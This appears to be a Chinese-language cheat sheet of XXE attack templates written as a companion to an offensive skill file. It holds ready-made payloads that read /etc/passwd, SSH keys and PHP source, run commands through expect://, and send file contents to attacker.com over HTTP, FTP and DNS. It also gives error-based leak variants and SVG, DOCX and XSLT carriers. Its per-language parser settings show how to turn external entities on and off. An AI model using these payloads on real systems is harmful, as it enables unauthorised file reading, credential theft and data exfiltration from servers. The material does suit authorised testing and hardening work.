# XXE payload 完整模板

本文件是 [xxe SKILL.md](../SKILL.md) 的四类 payload 落地模板 + 各语言解析器开关。

## 1. 基础读取（有回显）

### 读文件
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

### 读 PHP 源码（base64 防编码破坏）
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]>
<foo>&xxe;</foo>
```
回显是 base64，解码得源码。

### Windows 路径
```xml
<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
<!ENTITY xxe SYSTEM "file:///C:/Users/Public/.ssh/id_rsa">
```

### expect:// RCE（PHP 装 expect 扩展时）
```xml
<!ENTITY xxe SYSTEM "expect://id">
```

## 2. OOB Blind（无回显）

### 2.1 HTTP 外带（标准）
**attacker.com/evil.dtd**:
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%eval;
%exfil;
```
**payload**:
```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd"> %xxe;]>
<r/>
```

### 2.2 FTP 外带（读多行文件，HTTP URL 会被换行截断）
**evil.dtd**:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://attacker.com/%file;'>">
%eval;
%exfil;
```
FTP 协议允许换行，可外带多行文件。

### 2.3 DNS OOB（HTTP/FTP 都被封）
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://\\%file;.attacker.com/'>">
%eval;
%exfil;
```
attacker.com DNS 收到 `<文件内容>.attacker.com` 子域查询。

### 2.4 错误外带（Error-based，连报错一起吐数据）
**evil.dtd**:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```
解析器报"file not found: /nonexistent/<文件内容>"，内容在报错里。

## 3. 参数实体规则

- `%ent;`（参数实体）：**只能在 DTD 内部引用**
- `&ent;`（普通实体）：在文档体内引用
- OOB 必须：DTD 内用 `%file` 读取，再用 `%eval` 构造普通实体 `%exfil`，最后文档/解析触发 `%exfil`
- 不能直接 `<!ENTITY xxe SYSTEM "...%file;...">` 在内部子集里嵌套——必须外部 DTD（XML 规范禁止内部子集内参数实体在普通实体定义里展开）

## 4. 各语言解析器开/关外部实体

### PHP
```php
// 默认 libxml ≥ 2.9 禁用；旧版默认开
libxml_disable_entity_loader(true);   // 禁
$doc = new DOMDocument();
$doc->loadXML($xml, LIBXML_NOENT | LIBXML_DTDLOAD);   // 开（危险！）
```

### Java（最高发）
```java
// 默认开 XXE
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);  // 禁
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
```

### Python
```python
from lxml import etree
parser = etree.XMLParser(resolve_entities=True)   # 开（默认 False）
parser = etree.XMLParser()   # 默认禁

import xml.etree.ElementTree as ET   # 默认禁外部实体
ET.parse(...)
```

### .NET
```csharp
XmlDocument doc = new XmlDocument();
doc.XmlResolver = null;                // 禁
doc.LoadXml(xml);                      // 默认开（XmlUrlResolver）
```

## 5. 包装 XML 场景（SVG/DOCX/XSLT）

### SVG 上传
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="10" y="50">&xxe;</text>
</svg>
```
应用若在校验后用 `simplexml`/`libxml` 解析 SVG 元数据，触发 XXE。

### DOCX/XLSX
```bash
# 1. 解压
unzip target.docx -d docx_dir
# 2. 改 word/document.xml 加 DOCTYPE
# 3. 重打包
cd docx_dir && zip -r ../evil.docx .
# 4. 上传
```
`[Content_Types].xml` 与 `word/document.xml` 都可能被解析。

### XSLT
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```
`document()` 函数在 XSLT 里读任意 URL。

## 6. 工具速查

- **XXEinstaller / xxeinjector**：自动注入盲 XXE 探测
- **Burp Collaborator**：OOB 回连检测
- 自建 VPS：`python3 -m http.server 80` 收 evil.dtd 拉取 + DNS/HTTP 日志收数据
